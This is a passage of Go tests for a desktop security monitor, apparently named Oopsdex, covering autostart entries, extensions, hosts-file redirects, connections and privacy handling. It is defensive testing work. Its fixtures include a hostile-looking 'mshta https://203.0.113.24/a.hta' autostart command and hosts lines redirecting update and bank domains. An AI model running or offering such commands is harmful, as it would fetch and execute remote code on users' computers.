package watch

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"maps"
	"net/netip"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/ultradevx/oopsdex/app/internal/clean"
	"github.com/ultradevx/oopsdex/app/internal/notice"
	"github.com/ultradevx/oopsdex/app/internal/settings"
	files "github.com/ultradevx/oopsdex/handbook"
	"github.com/ultradevx/oopsdex/internal/guard"
	"github.com/ultradevx/oopsdex/internal/handbook"
)

// computer is a computer for the tests: what is on it, and what somebody sees of the app.
type computer struct {
	starts      []guard.Start
	unread      []string
	connections []guard.Connection
	unseen      []string
	extensions  []guard.Extension
	browsers    []guard.BrowserExtension
	closed      []string // files of browsers that nobody can read
	hosts       []guard.Finding
	hostsClosed []string
	listeners   []guard.Listener
	notSeen     []string         // of the listeners
	udp         []guard.Listener // the programs that wait for UDP messages
	udpNotSeen  []string
	network     []guard.NetworkSetting
	netClosed   []string
	who         guard.Stops
	stopped     []string
	stopping    func(force bool) error // what happens when somebody stops a program
	paused      map[int]bool
	pausing     error
	folders     map[int]string // where programs run
	startup     bool
	broken      error // of the start with the computer
	open        bool  // the window

	now     time.Time
	notices []string
	known   string
	watch   *Watch
}

func (c *computer) pause(r guard.Running, on bool) error {
	c.stopped = append(c.stopped, fmt.Sprint(r.PID, " paused ", on))
	if c.pausing == nil {
		c.paused = map[int]bool{r.PID: on}
	}
	return c.pausing
}

func (c *computer) On() bool                { return c.startup }
func (c *computer) Mine(s guard.Start) bool { return s.Name == "Oopsdex" }
func (c *computer) Set(on bool) error {
	if c.broken == nil {
		c.startup = on
	}
	return c.broken
}

func newComputer(t *testing.T) *computer {
	t.Helper()
	signs, err := handbook.LoadSigns(files.Files)
	if err != nil {
		t.Fatal(err)
	}
	checks, err := handbook.LoadChecks(files.Files)
	if err != nil {
		t.Fatal(err)
	}
	folder := t.TempDir()
	c := &computer{now: time.Date(2026, 3, 9, 14, 2, 0, 0, time.Local), known: filepath.Join(folder, "guard.json")}
	c.extensions = []guard.Extension{{ID: "maker.colours", Version: "1.2", Editor: "VS Code"}, {ID: "maker.file", Version: "3", Editor: "Cursor", FromFile: true}}
	c.watch = New(Options{
		Computer: Computer{
			Starts:      func() ([]guard.Start, []string) { return c.starts, c.unread },
			Connections: func() ([]guard.Connection, []string) { return c.connections, c.unseen },
			Extensions:  func() []guard.Extension { return c.extensions },
			Browsers:    func() ([]guard.BrowserExtension, []string) { return c.browsers, c.closed },
			Hosts:       func() ([]guard.Finding, []string) { return c.hosts, c.hostsClosed },
			Listeners:   func() ([]guard.Listener, []string) { return c.listeners, c.notSeen },
			UDP:         func() ([]guard.Listener, []string) { return c.udp, c.udpNotSeen },
			Network:     func() ([]guard.NetworkSetting, []string) { return c.network, c.netClosed },
			WhoStops: func(l guard.Listener) (guard.Stops, guard.Running) {
				if l.PID == 0 || c.who != guard.StopsUser {
					return c.who, guard.Running{}
				}
				return c.who, guard.Running{PID: l.PID, Program: l.Program, Started: uint64(l.PID) * 10}
			},
			Stop: func(r guard.Running, force bool) error {
				c.stopped = append(c.stopped, fmt.Sprint(r.PID, " ", r.Program, " ", force))
				return c.stopping(force)
			},
			Pause:  func(r guard.Running) error { return c.pause(r, true) },
			Resume: func(r guard.Running) error { return c.pause(r, false) },
			Activity: func(pid int) (guard.Activity, bool) {
				if pid == 5 {
					return guard.Activity{Since: c.now.Add(-3 * time.Hour), Paused: c.paused[pid]}, true
				}
				return guard.Activity{}, false
			},
			WorkFolders: func([]int) map[int]string { return maps.Clone(c.folders) },
		},
		Signs: signs, Clean: clean.New(checks), Known: c.known, Startup: c, Program: "/opt/oopsdex",
		Settings: answered(filepath.Join(folder, "app.json")),
		Notify: func(list ...notice.Notice) {
			for _, n := range list {
				c.notices = append(c.notices, n.Title)
			}
		},
		Changed: func() {},
		Visible: func() bool { return c.open },
		Tray:    func() bool { return true },
	})
	c.watch.now = func() time.Time { return c.now }
	return c
}

// answered are the settings after the first start.
func answered(file string) *settings.Settings {
	s := settings.Open(file)
	s.Asked = true
	return s
}

// first is the start of the app.
func (c *computer) first() {
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	c.watch.Run(ctx)
}

// later is the next look at everything.
func (c *computer) later() {
	c.now = c.now.Add(30 * time.Second)
	c.watch.tick(0)
}

func (c *computer) wantNotices(t *testing.T, want ...string) {
	t.Helper()
	if !slices.Equal(c.notices, want) {
		t.Errorf("got the notifications %q, want %q", c.notices, want)
	}
	c.notices = nil
}

func (c *computer) wantTitle(t *testing.T, want string) View {
	t.Helper()
	v := c.watch.View()
	if v.Title != want {
		t.Errorf("the page says %q, want %q", v.Title, want)
	}
	return v
}

func start(name, command string) guard.Start {
	return guard.Start{Name: name, Command: command, Program: strings.Fields(command)[0], From: "HKCU Run"}
}

func talks(program, to string) guard.Connection {
	return guard.Connection{Program: program, Name: filepath.Base(program), Remote: netip.MustParseAddrPort(to)}
}

const bad = "mshta https://203.0.113.24/a.hta"

func TestFirstLook(t *testing.T) {
	c := newComputer(t)
	c.wantTitle(t, "Oopsdex is looking at your computer")
	c.starts = []guard.Start{start("Editor", "/opt/editor"), start("Oopsdex", "/opt/oopsdex --hidden")}
	c.unread = []string{"/etc/crontab"}
	c.first()
	v := c.wantTitle(t, "Oopsdex is watching")
	if v.Looked != "1 program that starts by itself, 2 editor extensions and 0 open connections" {
		t.Errorf("looked at %q", v.Looked) // Oopsdex itself doesn't count
	}
	if !strings.Contains(v.Text, "no sign of malware. That doesn't mean that there is none") {
		t.Errorf("the text promises too much: %q", v.Text)
	}
	if len(v.Extensions) != 1 || v.Extensions[0] != (Extension{"maker.file 3", "Cursor"}) || !slices.Equal(v.Unread, c.unread) {
		t.Errorf("got %v and %v", v.Extensions, v.Unread)
	}
	c.wantNotices(t)
}

func TestFirstLookWithFinding(t *testing.T) {
	for _, open := range []bool{false, true} {
		c := newComputer(t)
		c.open = open
		c.starts = []guard.Start{start("Loader", bad)}
		c.first()
		if open { // the window shows it
			c.wantNotices(t)
		} else {
			c.wantNotices(t, "Look at Loader")
		}
		v := c.wantTitle(t, "One program wants to stay on your computer")
		if i := v.Items[0]; i.When == "" || strings.Contains(i.Says, "new") || i.Why == "" || i.Do == "" || i.Short == "" || i.Folder {
			t.Errorf("got %+v", i)
		}
	}
}

func TestNewPrograms(t *testing.T) {
	c := newComputer(t)
	c.starts = []guard.Start{start("Editor", "/opt/editor")}
	c.first()
	c.starts = append(c.starts, start("Chat", "/opt/chat"), start("Loader", bad), start("Oopsdex", "/opt/oopsdex --hidden"))
	c.later()
	c.wantNotices(t, "Chat starts by itself now", "Look at Loader")
	v := c.wantTitle(t, "One program wants to stay on your computer")
	if says := v.Items[0].Says; says != "starts by itself with the computer, and is new since 14:02" {
		t.Errorf("got %q", says)
	}
	if len(v.News) != 1 || v.News[0].Name != "Chat" || v.News[0].At != "14:02" {
		t.Errorf("got the news %+v", v.News)
	}

	c.starts[0] = start("Editor", "/opt/other")
	c.later()
	c.wantNotices(t, "Editor has another command now")

	c.starts = slices.Delete(c.starts, 2, 3)
	c.later()
	v = c.wantTitle(t, "One program wanted to stay on your computer")
	if says := v.Items[0].Says; says != "started by itself with the computer. It was there from 14:02 to 14:03, and isn't there any more" || !v.Items[0].Gone {
		t.Errorf("got %q", says)
	}
	c.starts = append(c.starts, start("Loader", bad))
	c.later()
	c.wantTitle(t, "One program wants to stay on your computer")
	c.wantNotices(t)
	if err := c.watch.Hide(v.Items[0].ID); err == nil {
		t.Error("it hides a program that still starts by itself")
	}
}

// What was there for a short time only is the interesting part. It must not disappear without an answer.
func TestGone(t *testing.T) {
	c := newComputer(t)
	c.starts = []guard.Start{start("Loader", bad)}
	c.first()
	c.wantNotices(t, "Look at Loader")
	c.starts = nil
	c.later()
	for range 3 {
		c.later()
	}
	v := c.wantTitle(t, "One program wanted to stay on your computer")
	if strings.Contains(v.Text, "no sign") {
		t.Errorf("got the text %q", v.Text)
	}
	if says := v.Items[0].Says; says != "started by itself with the computer. It was there until 14:02, and isn't there any more" {
		t.Errorf("got %q", says)
	}
	if err := c.watch.Hide(v.Items[0].ID); err != nil {
		t.Fatal(err)
	}
	c.wantTitle(t, "Oopsdex is watching")
	c.starts = []guard.Start{start("Loader", bad)}
	c.later()
	c.wantNotices(t, "Look at Loader") // it is back
	c.wantTitle(t, "One program wants to stay on your computer")

	// Another command in the same place is the same program.
	c.starts = []guard.Start{start("Loader", "mshta https://203.0.113.25/b.hta")}
	c.later()
	if v := c.wantTitle(t, "One program wants to stay on your computer"); !strings.Contains(v.Items[0].Command, "203.0.113.25") {
		t.Errorf("got %+v", v.Items)
	}
}

// The first start is over when somebody says so, and not before. What somebody should look at is there at once.
func TestFirstStart(t *testing.T) {
	c := newComputer(t)
	c.watch.o.Settings.Asked = false
	c.starts = []guard.Start{start("Loader", bad)}
	c.first()
	if err := c.watch.SetStartup(true); err != nil {
		t.Fatal(err)
	}
	if v := c.watch.View(); !v.First || len(v.Items) != 1 || v.Top != TopItem {
		t.Errorf("got %+v", v)
	}
	if err := c.watch.EndFirstStart(false); err != nil || c.watch.View().First || !c.watch.o.Settings.Asked {
		t.Errorf("it comes back: %v", err)
	}
	if !c.watch.View().Tea {
		t.Error("the question for a tea was there already")
	}
	if err := c.watch.TeaShown(); err != nil || c.watch.View().Tea || !c.watch.o.Settings.Tea {
		t.Errorf("the question for a tea comes back: %v", err)
	}
}

// What somebody copies is private. So Oopsdex only looks at it if they have read about it, or said yes.
func TestCopied(t *testing.T) {
	c := newComputer(t)
	c.watch.o.Settings.Asked = false
	if c.watch.LooksAtCopied() {
		t.Error("it looks, but nobody has read about it")
	}
	if err := c.watch.EndFirstStart(false); err != nil || c.watch.LooksAtCopied() || c.watch.View().LooksCopied != "" {
		t.Errorf("somebody skipped the first steps, but it looks: %v", err)
	}
	if err := c.watch.EndFirstStart(true); err != nil || !c.watch.LooksAtCopied() || c.watch.View().LooksCopied != "on" {
		t.Errorf("somebody has read it, but it doesn't look: %v", err)
	}
	c.watch.Stop(time.Hour)
	if c.watch.LooksAtCopied() {
		t.Error("somebody stopped Oopsdex, but it looks")
	}
	c.watch.Start()
	if err := c.watch.SetCopied(false); err != nil || c.watch.LooksAtCopied() {
		t.Errorf("somebody said no, but it looks: %v", err)
	}
	// The steps can come again. The answer from before counts.
	if err := c.watch.EndFirstStart(true); err != nil || c.watch.View().LooksCopied != "off" {
		t.Errorf("the no is lost: %v", err)
	}
	if err := c.watch.SetCopied(true); err != nil || !c.watch.LooksAtCopied() {
		t.Errorf("got %v", err)
	}
}

// A sign from the handbook says more than an unusual folder, also if it is older.
func TestSignsFirst(t *testing.T) {
	c := newComputer(t)
	c.starts = []guard.Start{start("Loader", bad)}
	c.first()
	c.starts = append(c.starts, start("Updater", "/home/sara/Downloads/updater"))
	c.later()
	if v := c.wantTitle(t, "Look at these 2 programs"); v.Items[0].Name != "Loader" {
		t.Errorf("%s comes first", v.Items[0].Name)
	}
}

// If a look never ends, the page must not say that Oopsdex is watching.
func TestLookHangs(t *testing.T) {
	c := newComputer(t)
	c.first()
	for range maxBeats - 1 {
		c.watch.beat()
	}
	c.wantTitle(t, "Oopsdex is watching")
	c.watch.beat()
	c.watch.beat()
	c.wantNotices(t, "Oopsdex can't look at your computer")
	if v := c.wantTitle(t, "Oopsdex can't look at your computer right now"); !strings.HasPrefix(v.Text, "Its last look was at 14:02.") {
		t.Errorf("got %q", v.Text)
	}
	c.later() // it answers again
	c.wantTitle(t, "Oopsdex is watching")

	c.starts = []guard.Start{start("Loader", bad)}
	c.later()
	c.notices = nil
	for range maxBeats {
		c.watch.beat()
	}
	if v := c.wantTitle(t, "One program wants to stay on your computer"); !strings.Contains(v.Note, "can't look") {
		t.Errorf("got the note %q", v.Note)
	}
	c.later()
	c.watch.Stop(time.Hour)
	for range maxBeats {
		c.watch.beat()
	}
	if v := c.watch.View(); v.Note != "Paused until 15:03" {
		t.Errorf("got the note %q", v.Note)
	}
}

// The page answers also while a look waits for a file.
func TestPageDoesNotWait(t *testing.T) {
	c := newComputer(t)
	c.first()
	c.watch.work.Lock() // a look reads a file on a disk that doesn't answer
	defer c.watch.work.Unlock()
	done := make(chan bool)
	go func() {
		c.watch.View()
		c.watch.beat()
		c.watch.Stop(time.Hour)
		done <- true
	}()
	select {
	case <-done:
	case <-time.After(10 * time.Second):
		t.Fatal("it waits")
	}
}

func TestExtensions(t *testing.T) {
	c := newComputer(t)
	c.first()
	c.wantNotices(t)
	c.extensions = append(c.extensions, guard.Extension{ID: "other.theme", Version: "1", Editor: "VS Code", FromFile: true}, guard.Extension{ID: "maker.go", Version: "2", Editor: "VS Code"})
	c.later()
	c.wantNotices(t, "other.theme is new in VS Code")
	v := c.watch.View()
	if len(v.News) != 1 || v.News[0].Name != "other.theme" || v.News[0].Says != "is an extension of VS Code that came from a file" || len(v.Extensions) != 2 {
		t.Errorf("got %+v and %+v", v.News, v.Extensions)
	}
	if err := c.watch.KnowExtensions(); err != nil {
		t.Fatal(err)
	}
	v = c.watch.View()
	if len(v.Extensions) > 0 || len(v.Known) != 2 || v.Known[0].Name != "maker.file 3" || v.Known[0].Note != "Extension of Cursor" {
		t.Errorf("got %+v and %+v", v.Extensions, v.Known)
	}
	c.later()
	c.wantNotices(t)
	if err := c.watch.TakeBack(v.Known[0].ID); err != nil {
		t.Fatal(err)
	}
	if v := c.watch.View(); len(v.Extensions) != 1 || len(v.Known) != 1 {
		t.Errorf("got %+v and %+v", v.Extensions, v.Known)
	}
}

func TestBrowsers(t *testing.T) {
	c := newComputer(t)
	pdf := guard.BrowserExtension{ID: "aaa", Name: "Quick PDF", Version: "1.2.0", Browser: "Chrome", Profile: "Default", Folder: `C:\Temp\pdf`, How: guard.FromFolder}
	c.browsers = []guard.BrowserExtension{pdf}
	if v := c.watch.View(); v.BrowsersLooked || len(v.Browsers) > 0 {
		t.Errorf("it hasn't looked yet: %+v", v.Browsers)
	}
	c.watch.lookAtBrowsers()
	c.wantNotices(t) // it was already there
	again := pdf
	again.Profile, again.AllWebsites = "Profile 2", true
	shop := guard.BrowserExtension{ID: "bbb", Name: "Shop Helper", Version: "3", Browser: "Edge", Profile: "Default", How: guard.ByPolicy}
	c.browsers = []guard.BrowserExtension{pdf, again, shop}
	c.watch.lookAtBrowsers()
	c.wantNotices(t, "Shop Helper is new in Edge")
	v := c.watch.View()
	if len(v.News) != 1 || v.News[0].Says != "is an extension of Edge that a policy installed" {
		t.Errorf("got %+v", v.News)
	}
	if len(v.Browsers) != 2 || v.Browsers[0].Name != "Quick PDF 1.2.0" || v.Browsers[0].Profiles != "Default, Profile 2" || !v.Browsers[0].All || v.Browsers[0].Folder != `C:\Temp\pdf` || v.Browsers[1].Says != "By a policy" || v.Browsers[1].All {
		t.Fatalf("got %+v", v.Browsers)
	}

	id := v.Browsers[0].ID
	if err := c.watch.KnowBrowser(id); err != nil {
		t.Fatal(err)
	}
	if err := c.watch.KnowBrowser(0); err == nil {
		t.Error("0 is no extension")
	}
	if v = c.watch.View(); v.Browsers[0].ID != 0 || v.Browsers[1].ID == 0 || len(v.Known) != 1 || v.Known[0].Name != "Quick PDF 1.2.0" || v.Known[0].Note != "Extension of Chrome" {
		t.Errorf("got %+v and %+v", v.Browsers, v.Known)
	}
	// The same name from another folder, or in a new version, is another extension.
	other, newer := pdf, pdf
	other.Folder, newer.Version = `C:\Downloads\pdf`, "1.3.0"
	c.browsers = []guard.BrowserExtension{pdf, other, newer}
	c.watch.lookAtBrowsers()
	c.wantNotices(t, "Quick PDF is new in Chrome", "Quick PDF is new in Chrome")
	if v = c.watch.View(); v.Browsers[0].ID != 0 || v.Browsers[1].ID == 0 || v.Browsers[2].ID == 0 {
		t.Errorf("got %+v", v.Browsers)
	}
	if err := c.watch.TakeBack(v.Known[0].ID); err != nil {
		t.Fatal(err)
	}
	if v = c.watch.View(); v.Browsers[0].ID == 0 || len(v.Known) > 0 {
		t.Errorf("got %+v and %+v", v.Browsers, v.Known)
	}

	// A file that can be read again brings no news.
	c.browsers, c.closed = nil, []string{"/home/sara/.config/google-chrome/Default/Preferences"}
	c.watch.lookAtBrowsers()
	if v = c.watch.View(); !slices.Contains(v.Unread, "/home/sara/.config/google-chrome/Default/Preferences") || !v.BrowsersClosed {
		t.Errorf("got %q, %v", v.Unread, v.BrowsersClosed)
	}
	// But one broken profile hides no news about the others.
	fresh := guard.BrowserExtension{ID: "ccc", Name: "Fresh", Browser: "Chrome", Profile: "Profile 7", How: guard.FromFolder}
	c.browsers = []guard.BrowserExtension{fresh}
	c.watch.lookAtBrowsers()
	c.wantNotices(t, "Fresh is new in Chrome")
	// Each browser calls its first profile Default.
	edge := guard.BrowserExtension{ID: "ddd", Name: "Other", Browser: "Edge", Profile: "Default", How: guard.FromFolder}
	c.browsers = append(c.browsers, edge)
	c.watch.lookAtBrowsers()
	c.wantNotices(t, "Other is new in Edge")
	c.closed = []string{`C:\Users\Sara\AppData\Local\Google\Chrome\User Data`} // all of Chrome
	c.watch.lookAtBrowsers()
	edge.ID, edge.Name = "eee", "Third"
	c.browsers = append(c.browsers, edge)
	c.watch.lookAtBrowsers()
	c.wantNotices(t, "Third is new in Edge")
	c.closed = []string{"/home/sara/.config/microsoft-edge/Default/Preferences"}
	c.watch.lookAtBrowsers()
	shop.Version = "4"
	c.browsers, c.closed = []guard.BrowserExtension{shop}, nil
	c.watch.lookAtBrowsers()
	c.wantNotices(t)

	// The same for the profiles of Firefox, on each system.
	for n, folder := range []string{"/home/sara/.mozilla/firefox/", `C:\Users\Sara\AppData\Roaming\Mozilla\Firefox\Profiles\`, "/Users/sara/Library/Application Support/Firefox/Profiles/"} {
		fox := guard.BrowserExtension{ID: fmt.Sprint("fox", n), Name: "Fox", Browser: "Firefox", Profile: "aB1.default", How: guard.NotFromStore}
		other := guard.BrowserExtension{ID: fmt.Sprint("other", n), Name: "Other", Browser: "Firefox", Profile: "x.work", How: guard.NotFromStore}
		c.browsers, c.closed = nil, []string{folder + "aB1.default" + folder[len(folder)-1:] + "extensions.json"}
		c.watch.lookAtBrowsers()
		c.browsers, c.closed = []guard.BrowserExtension{fox, other}, nil
		c.watch.lookAtBrowsers()
		c.wantNotices(t, "Other is new in Firefox")
	}
	if v := c.watch.View(); v.Browsers[0].Page != "about:addons" {
		t.Errorf("got %+v", v.Browsers[0])
	}
}

func line(name, address string, n int) guard.Finding {
	return guard.Finding{Setting: &guard.Setting{Name: name, File: "/etc/hosts", Line: n, Text: address + " " + name}, Why: "Why.", Do: "Do."}
}

func TestHosts(t *testing.T) {
	c := newComputer(t)
	c.first()
	c.wantNotices(t)
	if v := c.watch.View(); v.Top != TopText || len(v.Hosts) > 0 {
		t.Errorf("got %s and %+v", v.Top, v.Hosts)
	}
	update := line("update.microsoft.com", "0.0.0.0", 3)
	c.hosts = []guard.Finding{update}
	c.later()
	c.wantNotices(t, "update.microsoft.com leads somewhere else")
	v := c.watch.View()
	if v.Top != TopHosts || strings.Contains(v.Text, "no sign of malware") || len(v.Hosts) != 1 || v.Hosts[0].ID == 0 || v.Hosts[0].Text != "0.0.0.0 update.microsoft.com" || v.Hosts[0].Line != 3 {
		t.Fatalf("got %s, %q and %+v", v.Top, v.Text, v.Hosts)
	}
	c.hosts = []guard.Finding{line("update.microsoft.com", "0.0.0.0", 4)} // somebody wrote a line above it
	c.later()
	c.wantNotices(t)

	if err := c.watch.KnowHost(0); err == nil {
		t.Error("0 is no line")
	}
	if err := c.watch.KnowHost(c.watch.View().Hosts[0].ID); err != nil {
		t.Fatal(err)
	}
	for range 2 { // at once, and after the next look
		if v = c.watch.View(); v.Top != TopText || len(v.Hosts) != 1 || v.Hosts[0].ID != 0 || len(v.Known) != 1 || v.Known[0].Name != "update.microsoft.com" {
			t.Errorf("got %s, %+v and %+v", v.Top, v.Hosts, v.Known)
		}
		c.later()
	}
	known, err := guard.OpenKnown(c.known) // what "oopsdex guard" reads
	if err != nil || !known.Has(update) {
		t.Errorf("the program for the terminal doesn't know it: %v", err)
	}

	c.hosts = []guard.Finding{line("update.microsoft.com", "203.0.113.9", 4), line("bank.example.com", "203.0.113.9", 5)} // another address is another line
	c.later()
	c.wantNotices(t, "update.microsoft.com leads somewhere else", "bank.example.com leads somewhere else")
	if v = c.watch.View(); v.Title != "Names on the internet lead somewhere else" || !strings.HasPrefix(v.Text, "2 lines") {
		t.Errorf("got %q and %q", v.Title, v.Text)
	}

	// Nobody can read the file now. So nobody knows that the lines are gone, and the warning stays.
	c.hosts, c.hostsClosed = nil, []string{"/etc/hosts"}
	c.later()
	if v = c.watch.View(); !slices.Contains(v.Unread, "/etc/hosts") || !v.HostsClosed || v.Top != TopHosts || len(v.Hosts) != 2 {
		t.Errorf("got %q, %v, %s and %+v", v.Unread, v.HostsClosed, v.Top, v.Hosts)
	}
	c.hosts, c.hostsClosed = []guard.Finding{update}, nil
	c.later()
	if err := c.watch.TakeBack(c.watch.View().Known[0].ID); err != nil {
		t.Fatal(err)
	}
	c.notices = nil
	c.later()
	if v = c.watch.View(); v.Top != TopHosts || v.Hosts[0].ID == 0 || len(v.Known) > 0 {
		t.Errorf("got %s, %+v and %+v", v.Top, v.Hosts, v.Known)
	}
}

// A program with a warning is more important than a line in the hosts file.
func TestHostsAndItem(t *testing.T) {
	c := newComputer(t)
	c.starts, c.hosts = []guard.Start{start("Strange", bad)}, []guard.Finding{line("update.microsoft.com", "0.0.0.0", 3)}
	c.first()
	if v := c.watch.View(); v.Top != TopItem || len(v.Hosts) != 1 {
		t.Errorf("got %s and %+v", v.Top, v.Hosts)
	}
}

// Names say which websites somebody visited, so they are only on the page that asks for them.
func TestNames(t *testing.T) {
	c := newComputer(t)
	a, b := netip.MustParseAddr("203.0.113.1"), netip.MustParseAddr("2001:db8::2")
	var asked [][]netip.Addr
	c.watch.o.Computer.Names = func(list []netip.Addr) map[netip.Addr][]string {
		asked = append(asked, list)
		return map[netip.Addr][]string{a: {"secret-shop.example", "www.secret-shop.example"}}
	}
	c.connections = []guard.Connection{talks("/opt/chat", "203.0.113.1:443"), talks("/tmp/strange", "203.0.113.1:443")}
	c.first()
	if len(asked) > 0 {
		t.Error("it asked, and nobody looks at the page")
	}
	for range 3 {
		if got := c.watch.Names().Names; len(got) != 1 || !slices.Equal(got["203.0.113.1"], []string{"secret-shop.example", "www.secret-shop.example"}) {
			t.Errorf("got %v", got)
		}
	}
	c.connections = append(c.connections, talks("/opt/chat", "[2001:db8::2]:443"))
	c.later()
	c.watch.Names()
	if len(asked) != 2 || !slices.Equal(asked[0], []netip.Addr{a}) || !slices.Equal(asked[1], []netip.Addr{b}) {
		t.Errorf("it asked about %v", asked)
	}
	everything, err := json.Marshal(c.watch.View())
	if err != nil || strings.Contains(string(everything), "secret-shop") || strings.Contains(strings.Join(c.notices, " "), "secret-shop") {
		t.Errorf("a name is outside of the page Connections: %v %s %q", err, everything, c.notices)
	}
	c.connections = nil
	c.later()
	if got := c.watch.Names().Names; len(got) > 0 || len(c.watch.addressNames) > 0 {
		t.Errorf("it still knows %v", got)
	}
}

// TestBrowsersRarely is about the files of the browsers, which can be large.
func TestBrowsersRarely(t *testing.T) {
	c := newComputer(t)
	looks := 0
	c.watch.o.Computer.Browsers = func() ([]guard.BrowserExtension, []string) { looks++; return nil, nil }
	for look := range 2*looksPerBrowser + 1 {
		c.watch.tick(look)
	}
	if looks != 3 {
		t.Errorf("it looked %d times in 10 minutes", looks)
	}
}

// "No program is online" would be wrong when Oopsdex can't see it.
func TestUnseen(t *testing.T) {
	c := newComputer(t)
	c.first()
	if v := c.watch.View(); v.NoProgram != "No program has an open connection." || v.Hidden != "" {
		t.Errorf("got %q and %q", v.NoProgram, v.Hidden)
	}
	c.unseen = []string{guard.Behind + "203.0.113.24:443", guard.Behind + "203.0.113.25:443"}
	c.watch.tick(1)
	v := c.watch.View()
	if want := "Your computer talks to 2 addresses, but Oopsdex can't see which programs do that."; v.NoProgram != "" || v.Hidden != want || !strings.HasSuffix(v.Text, want) {
		t.Errorf("got %q, %q and %q", v.NoProgram, v.Hidden, v.Text)
	}
	if !strings.HasSuffix(v.Looked, " and 2 open connections") {
		t.Errorf("got %q", v.Looked)
	}
	c.unseen = c.unseen[:1]
	c.connections = []guard.Connection{talks("/opt/chat", "203.0.113.24:443")}
	c.watch.tick(1)
	if v := c.watch.View(); v.Hidden != "Your computer also talks to 1 address, but Oopsdex can't see which program does that." || v.NoProgram != "" {
		t.Errorf("got %q", v.Hidden)
	}
	c.unseen = nil
	c.watch.tick(1)
	if v := c.watch.View(); v.Hidden != "" || v.NoProgram != "" {
		t.Errorf("got %q and %q", v.NoProgram, v.Hidden)
	}
	c.unseen, c.connections = []string{"the programs of other users"}, nil // macOS
	c.watch.tick(1)
	if v := c.watch.View(); !strings.HasPrefix(v.NoProgram, "Oopsdex sees no program") {
		t.Errorf("got %q", v.NoProgram)
	}
}

// If the system can't answer for a place, nobody removed what is there.
func TestUnreadPlace(t *testing.T) {
	c := newComputer(t)
	c.starts = []guard.Start{start("Loader", bad)}
	c.first()
	c.starts, c.unread = nil, []string{"HKCU Run"}
	c.later()
	c.wantTitle(t, "One program wants to stay on your computer")
}

func TestConnections(t *testing.T) {
	c := newComputer(t)
	c.first()
	c.connections = []guard.Connection{
		talks("/opt/node", "104.16.24.34:443"), talks("/opt/node", "104.16.24.34:443"), talks("/opt/node", "192.168.1.44:631"),
		talks("/tmp/.x/run", "203.0.113.24:4444"), talks("/opt/chat", "[2606:4700::1]:443"),
	}
	c.watch.tick(1)
	c.wantNotices(t, "run is online")
	v := c.wantTitle(t, "One program in an unusual place is online")
	if says := v.Items[0].Says; says != "talked to 203.0.113.24 (port 4444) at 14:02" {
		t.Errorf("got %q", says)
	}
	var names []string
	for _, p := range v.Programs {
		names = append(names, p.Name)
	}
	if !slices.Equal(names, []string{"run", "chat", "node"}) { // what somebody should look at is the first one
		t.Errorf("got the order %v", names)
	}
	if v.Programs[0].Item != v.Items[0].ID || v.Programs[0].Short == "" || v.Programs[1].Item != 0 {
		t.Errorf("got %+v", v.Programs)
	}
	addresses := slices.Clone(v.Programs[2].Addresses)
	for i := range addresses {
		addresses[i].Copy = 0 // see TestCopy
	}
	if want := []Address{{"104.16.24.34", 443, 2, false, 0}, {"192.168.1.44", 631, 1, true, 0}}; !slices.Equal(addresses, want) {
		t.Errorf("got %v, want %v", addresses, want)
	}
	c.watch.tick(2)
	c.wantNotices(t) // once is enough
}

func TestKnow(t *testing.T) {
	program := filepath.Join(t.TempDir(), "run") // a temporary folder, so it is an unusual place
	if err := os.WriteFile(program, []byte("x"), 0o700); err != nil {
		t.Fatal(err)
	}
	c := newComputer(t)
	c.starts = []guard.Start{start("Run", program), start("Loader", bad)}
	c.connections = []guard.Connection{talks(program, "203.0.113.24:443")}
	c.first()
	v := c.wantTitle(t, "Look at these 2 programs") // that one starts by itself and is online is one thing
	at := slices.IndexFunc(v.Items, func(i Item) bool { return i.Name == "Run" })
	id := v.Items[at].ID
	if also := v.Items[at].Also; !slices.Equal(also, []string{"It also talked to 203.0.113.24 at 14:02."}) {
		t.Errorf("got %q", also)
	}
	if v.Programs[0].Item != id {
		t.Errorf("the page with the connections doesn't show it: %+v", v.Programs)
	}
	if got, err := c.watch.Program(id); got != program || err != nil || !v.Items[at].Folder {
		t.Errorf("got the file %q, %v", got, err)
	}
	if err := c.watch.Know(id); err != nil {
		t.Fatal(err)
	}
	v = c.wantTitle(t, "Oopsdex won't show Run again")
	if len(v.Items) != 1 || v.Items[0].Name != "Loader" { // the start of the same file is known, too
		t.Errorf("got %+v", v.Items)
	}
	c.watch.Next()
	c.wantTitle(t, "One program wants to stay on your computer")
	if err := c.watch.Know(id); err == nil {
		t.Error("no error for something that isn't there any more")
	}
	if len(v.Known) != 2 || v.Known[0].Name != "run" && v.Known[0].Name != "Run" {
		t.Errorf("got the list %+v", v.Known)
	}

	again := newComputer(t)
	again.watch.o.Known = c.known
	again.watch = New(again.watch.o)
	again.starts, again.connections = c.starts, c.connections
	again.first()
	again.wantNotices(t, "Look at Loader") // the next start of the app remembers it

	// "oopsdex guard --trust" in the meantime.
	other, err := guard.OpenKnown(c.known)
	if err != nil {
		t.Fatal(err)
	}
	c.watch.mu.Lock()
	loader := c.watch.items[0].Findings
	c.watch.mu.Unlock()
	if err := other.Add(loader...); err != nil {
		t.Fatal(err)
	}
	os.Chtimes(c.known, time.Time{}, time.Now().Add(time.Hour)) // the clock of the disk can be slow
	c.later()
	if v := c.wantTitle(t, "Oopsdex is watching"); !strings.Contains(v.Text, "except for programs that you know") {
		t.Errorf("it says that it found nothing: %q", v.Text)
	}
}

// Two commands of the same program are two things. Who knows one doesn't know the other.
func TestKnowOneCommand(t *testing.T) {
	c := newComputer(t)
	c.starts = []guard.Start{start("Loader", bad), start("Other", "mshta https://203.0.113.25/b.hta")}
	c.first()
	v := c.wantTitle(t, "Look at these 2 programs")
	if err := c.watch.Know(v.Items[0].ID); err != nil {
		t.Fatal(err)
	}
	c.watch.Next()
	c.wantTitle(t, "One program wants to stay on your computer")
}

// Two scripts of the same program are two things, too.
func TestKnowOneScript(t *testing.T) {
	c := newComputer(t)
	for _, name := range []string{"a", "b"} {
		script := "/tmp/" + name + ".js"
		c.starts = append(c.starts, guard.Start{Name: name, Command: "/usr/bin/node " + script, Program: "/usr/bin/node", Script: script, From: "cron"})
	}
	c.first()
	v := c.wantTitle(t, "Look at these 2 programs")
	if v.Items[0].Script != "/tmp/b.js" || v.Starts[0].Script != "/tmp/a.js" {
		t.Errorf("the scripts are missing: %+v and %+v", v.Items[0], v.Starts[0])
	}
	if err := c.watch.Know(v.Items[0].ID); err != nil {
		t.Fatal(err)
	}
